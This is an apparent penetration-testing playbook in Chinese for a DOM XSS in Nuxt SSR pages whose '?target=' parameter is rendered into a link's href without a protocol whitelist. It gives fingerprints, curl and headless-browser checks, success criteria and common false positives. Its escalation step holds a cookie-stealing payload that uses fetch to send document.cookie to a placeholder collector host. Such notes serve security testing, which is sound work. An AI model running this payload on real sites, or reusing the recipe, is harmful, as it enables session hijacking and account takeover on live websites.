# Nuxt SSR 页面 `?target=` 接受 javascript: 伪协议 → 同源 DOM XSS

## 指纹
- Nuxt SSR 路由 `pages/inclusionid/_id`（chunk 形如 `/_nuxt/inclusionid/_id.<hash>.js`）。
- asyncData 直接把 `route.query.target` 赋给 `url`，模板 `<a :href="url">`，无协议白名单。
- 页面自带「离开本站」提示文案，受害者点击该链接即触发。

## 前置
- 无需登录。
- 需要受害者**一次点击**（访问 `/inclusionid/<id>?target=javascript:...` 后点页面上由 target 渲染出的链接）。
- 站点 token 若由前端 js-cookie 写入（非 HttpOnly / 非 Secure），即可被该源内脚本直接读取。

## 复现步骤
1) 静态确认（服务端是否原样回显）：
```bash
curl -sS --noproxy '*' \
  'https://<HOST>/inclusionid/1234?target=javascript:window.__or%3D1' \
  | grep -o '<a href="[^"]*"'
# 期望：<a href="javascript:window.__or=1"
```

2) 浏览器确认执行（headless Chrome + CDP）：
- 打开上述 URL；
- `document.querySelector('.inclusion-intro a').getAttribute('href') === 'javascript:window.__or=1'`
- `.click()` 后 `window.__or === 1`，且 `location.href` 仍为本站 origin（脚本在同源执行，不是跳转）。

3) 升级会话劫持（token Cookie 非 HttpOnly 时）：
```text
target=javascript:fetch('https://<回显端>/?c='+encodeURIComponent(document.cookie))
```

## 判据
- curl 只证明 href 原样输出；必须浏览器点击后确认脚本在品牌域 origin 内执行（window 变量被改写、location 未变）。
- 若点击后跳 about:blank/外域，或脚本未执行 → 不成立（可能已加协议白名单或 CSP）。

## 失败 / 常见误判
- 参数未做 URL 编码（`javascript:window.__or=1` 的 `:`/`=` 被截断）→ 用 `%3A`/`%3D`。
- 页面路由/渲染方式改版 → 重新拉 `/_nuxt` 静态资源 grep `target` 与 `href`。
- CSP 限制（script-src 无 unsafe-inline 时 javascript: URI 通常被拦截）→ 先看响应头。
- 只输出 href 不做点击实测 = 最常见假阳性（很多框架会二次 encode 或 sanitize）。
- 影响取决于 Cookie 属性：token 若 HttpOnly，则只能做同源请求动作，不能直接外带凭据。